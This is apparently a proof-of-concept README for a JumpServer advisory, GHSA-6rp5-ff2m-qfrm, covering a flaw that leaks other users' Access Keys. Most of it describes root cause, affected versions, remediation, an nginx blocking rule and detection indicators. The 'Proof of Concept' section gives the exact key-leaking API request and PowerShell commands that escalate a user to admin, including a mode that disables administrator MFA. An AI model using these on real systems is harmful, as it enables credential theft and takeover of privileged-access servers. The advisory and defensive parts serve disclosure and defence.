# JumpServer Access Key Exposure – GHSA-6rp5-ff2m-qfrm

![Vulnerability](https://img.shields.io/badge/Severity-HIGH-orange)
![CVSS](https://img.shields.io/badge/CVSS-8.8-red)
![Authentication](https://img.shields.io/badge/Authentication-Required-yellow)
![Platform](https://img.shields.io/badge/Platform-JumpServer-blue)
![Status](https://img.shields.io/badge/Status-Patched-brightgreen)

A Proof of Concept (PoC) repository for **GHSA-6rp5-ff2m-qfrm**, a high-severity authorization vulnerability in JumpServer that can expose Access Key credentials belonging to other users, including administrators and internal components.

---

## Table of Contents

- [Overview](#overview)
- [Vulnerability Information](#vulnerability-information)
- [Affected Versions](#affected-versions)
- [Technical Details](#technical-details)
- [Root Cause](#root-cause)
- [Exploitation Prerequisites](#exploitation-prerequisites)
- [Proof of Concept](#proof-of-concept)
- [Security Impact](#security-impact)
- [Remediation](#remediation)
- [Detection and Investigation](#detection-and-investigation)
- [References](#references)
- [Disclaimer](#disclaimer)
- [Credits](#Credits)

## Overview

JumpServer is an open-source Privileged Access Management (PAM) platform used to manage and audit access to infrastructure and sensitive resources.

GHSA-6rp5-ff2m-qfrm identifies an improper access control vulnerability in JumpServer's API filtering and serializer selection mechanisms.

The vulnerability allows an authenticated low-privileged user to bypass the intended authorization boundaries of certain API endpoints and access Access Key records belonging to other users.

Under certain conditions, exposed records may contain sensitive Access Key information, including credentials associated with privileged users or internal JumpServer components.

The vulnerability results from the combination of two implementation flaws:

1. Improper queryset manipulation through the generic filtering backend.
2. Client-controlled serializer selection through request parameters.

**The combination of these issues can result in unauthorized Access Key disclosure.**

## Vulnerability Information

| Attribute | Value |
|---|---|
| Advisory ID | GHSA-6rp5-ff2m-qfrm |
| Product | JumpServer |
| Vulnerability Type | Improper Access Control |
| Severity | High |
| CVSS Score | 8.8 |
| CVSS Version | 3.1 |
| Authentication Required | Yes |
| User Interaction | None |
| Attack Vector | Network |
| CVE | Not assigned |
| Disclosure Date | September 8, 2026 |

### CVSS Vector

`CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:H`

## Affected Versions

The following JumpServer releases are affected:

| Version | Affected Versions | Fixed Version |
|---|---|---|
| V3 | >= 3.7.0 and < 3.10.23 LTS | 3.10.23 LTS |
| V4 | >= 4.0.0 and < 4.10.19 LTS | 4.10.19 LTS |

Both Community Edition and Enterprise Edition are affected.

## Technical Details

### 1. Improper Queryset Manipulation

JumpServer previously used a generic filtering backend for common API list views.

The filtering mechanism supported relational operators through the `_rel` query parameter.

Under certain conditions, the filtering backend could negate the entire queryset rather than only the client-supplied filtering expression.

This behavior could affect existing authorization and ownership restrictions.

Consequently, records that should have remained inaccessible to the requesting user could become part of the resulting queryset.

### 2. Client-Controlled Serializer Selection

The second issue involves serializer selection.

In affected implementations, the API allowed the client to influence serializer selection through a request parameter.

This could cause a list API request to use a serializer intended for another operation.

Different serializers may expose different fields. Consequently, a serializer intended for a more privileged operation could expose sensitive information that would normally be excluded from a standard list response.

### 3. Combined Vulnerability

The two issues become particularly dangerous when combined:

- Queryset manipulation affects which records are returned.
- Serializer manipulation affects which fields are exposed.
- Existing authorization boundaries can therefore be bypassed, potentially exposing sensitive Access Key information.

This is an authorization and information disclosure vulnerability rather than a traditional authentication bypass.

## Root Cause

The vulnerability originates from insufficient separation between client-controlled query parameters and server-enforced authorization and serialization logic.

The primary architectural issues are:

- Generic filtering logic capable of modifying the complete queryset.
- Authorization constraints being vulnerable to subsequent queryset manipulation.
- Serializer selection influenced by untrusted request parameters.
- Insufficient enforcement of server-side authorization boundaries.

The vendor addressed these issues by removing the generic `_rel=or/not` queryset manipulation backend from common API views and removing client-controlled serializer action selection.

## Exploitation Prerequisites

The following conditions are required for vulnerability assessment:

- A vulnerable JumpServer installation.
- Network access to the relevant JumpServer API endpoints.
- Valid authentication credentials belonging to a low-privileged user.

Administrative privileges are not required.

No additional user interaction is required.

## Proof of Concept

This repository provides a controlled vulnerability verification workflow for authorized JumpServer security assessments.

### Manual Mode
1. Send this request to get `AccessKeyID` and `AccessKeySecret`
```text
http://JUMPSERVER_ADDRESS/api/v1/authentication/access-keys/?_rel=not&action=create
```
2. Use the following command to escalate a low-privileged user to `admin`
```powershell
.\Invoke-JSPrivEsc.ps1 `
        -JumpServerUrl "http://JUMPSERVER_ADDRESS" `
        -AccessKeyID "ID" ` #(ex. 22268d1a-3fdf-4a76-8a4d-f7fef99ddb56)
        -AccessKeySecret "SECRET" ` #(ex. upe8ME9pAa3UyhiFXwzXH2Aou1rRjklfYPfU)
        -TargetUsername "Target_LOW_Privileged_ACCOUNT"
```

> [!NOTE]
> IF one SECRET and ID is not working use other ones, the best one should be lion or chen

### Auto Mode

- **Mode-1**: leak all keys, test them, pick the best one, then escalate
```powershell
 .\Invoke-JSPrivEsc.ps1 `
        -JumpServerUrl "http://JUMPSERVER_ADDRESS" `
        -Username "YOUR_LOW_PRIVILEGED_USER `
        -Password "YOUR_PASSWORD" `
        -TargetUsername "Target_LOW_Privileged_ACCOUNT" #(it can your account again to self escalate the account)
```

- **Mode-2**: Your account itself has MFA: supply its current OTP code
```powershell
.\Invoke-JSPrivEsc.ps1 `
        -JumpServerUrl "http://JUMPSERVER_ADDRESS" `
        -Username "YOUR_LOW_PRIVILEGED_USER" `
        -Password "YOUR_PASSWORD" `
        -UserMfaCode "YOUR_MFA" `
        -TargetUsername "Target_LOW_Privileged_ACCOUNT"
```

- **Mode-3**:  Admin MFA enabled, no MFA code available to you (Disable MFA)
```powershell
.\Invoke-JSPrivEsc.ps1 `
        -JumpServerUrl "http://JUMPSERVER_ADDRESS" `
        -Username "YOUR_LOW_PRIVILEGED_USER" `
        -Password "YOUR_PASSWORD" `
        -UserMfaCode "YOUR_MFA" `
        -TargetUsername "Target_LOW_Privileged_ACCOUNT" `
        -DisableAdminMfa
```

### Expected Results

| Environment | Expected Security Behavior |
|---|---|
| Vulnerable release | Authorization boundaries will be bypassed |
| Patched release | Unauthorized Access Key records must remain inaccessible |
| Patched release with filtering workaround | Requests containing the blocked filtering parameter should be rejected |

The verification process should record response status codes, response structure, and authorization behavior while redacting all credential values.

**Important:** Do not publish real Access Key secrets, TempTokens, authentication cookies, or other sensitive information in PoC output, screenshots, or repository commits.

## Security Impact

Successful exploitation may result in:

- Unauthorized disclosure of Access Keys belonging to other users.
- Exposure of administrator-associated credentials.
- Exposure of credentials belonging to internal JumpServer components.
- Unauthorized access to additional JumpServer API resources.
- Potential privilege escalation depending on the permissions associated with exposed credentials.
- Increased risk of persistent unauthorized access due to long-lived credentials.

The actual impact depends on the permissions associated with the exposed Access Keys and the deployment configuration.

## Remediation

### 1. Upgrade JumpServer

The recommended remediation is upgrading to a patched release:

- V3: 3.10.23 LTS or later.
- V4: 4.10.19 LTS or later.

Prefer the latest supported security release.

### 2. Temporary Mitigation

If immediate upgrading is not possible, administrators can block requests containing the affected `_rel` filtering parameter at the Nginx layer.

Example configuration:

```nginx
location / {
    if ($args ~* "(^|&)(_|%5f)(r|%72)(e|%65)(l|%6c)=") {
        return 400;
    }

    # Existing configuration
}
```

Apply the configuration and reload Nginx.

This is a temporary workaround and does not replace upgrading to a patched release.

### 3. Credential Rotation

If exploitation is suspected:

- Identify potentially exposed Access Keys.
- Revoke and regenerate affected credentials.
- Rotate credentials belonging to internal JumpServer components where necessary.
- Review API authentication logs.
- Investigate unexpected authentication activity.
- Review privileged account activity.

## Detection and Investigation

Security teams should investigate the following indicators:

- API requests containing `_rel` query parameters.
- URL-encoded variations of `_rel`.
- Unusual requests to common API list endpoints.
- Unexpected Access Key enumeration activity.
- API requests made by ordinary users accessing resources outside their normal authorization scope.
- Authentication activity associated with unexpected Access Key credentials.

Review reverse proxy access logs, JumpServer application logs, and API authentication records.

Note that the presence of `_rel` alone does not establish successful exploitation. Correlate requests with response behavior and subsequent authentication activity.

## References

- [GitHub Security Advisory – GHSA-6rp5-ff2m-qfrm](https://github.com/jumpserver/jumpserver/security/advisories/GHSA-6rp5-ff2m-qfrm)
- [JumpServer Official Security Announcement – September 9, 2026](https://www.jumpserver.com/blog/jumpserver-vulnerability-advisory-2026-09-09)
- [JumpServer Official Repository](https://github.com/jumpserver/jumpserver)

## Disclaimer

This repository is intended for educational purposes, vulnerability research, and authorized security assessments.

Only test systems that you own or have explicit permission to assess.

The author assumes no responsibility for unauthorized use, damage, credential exposure, or other consequences resulting from misuse of the information provided in this repository.

## Credits

- @sajjadhaqi for initial research and finding
- @Git-K3rnel (Amin Aliakbari) for creating PowerShell PoC script
- DeepSeek V4.1
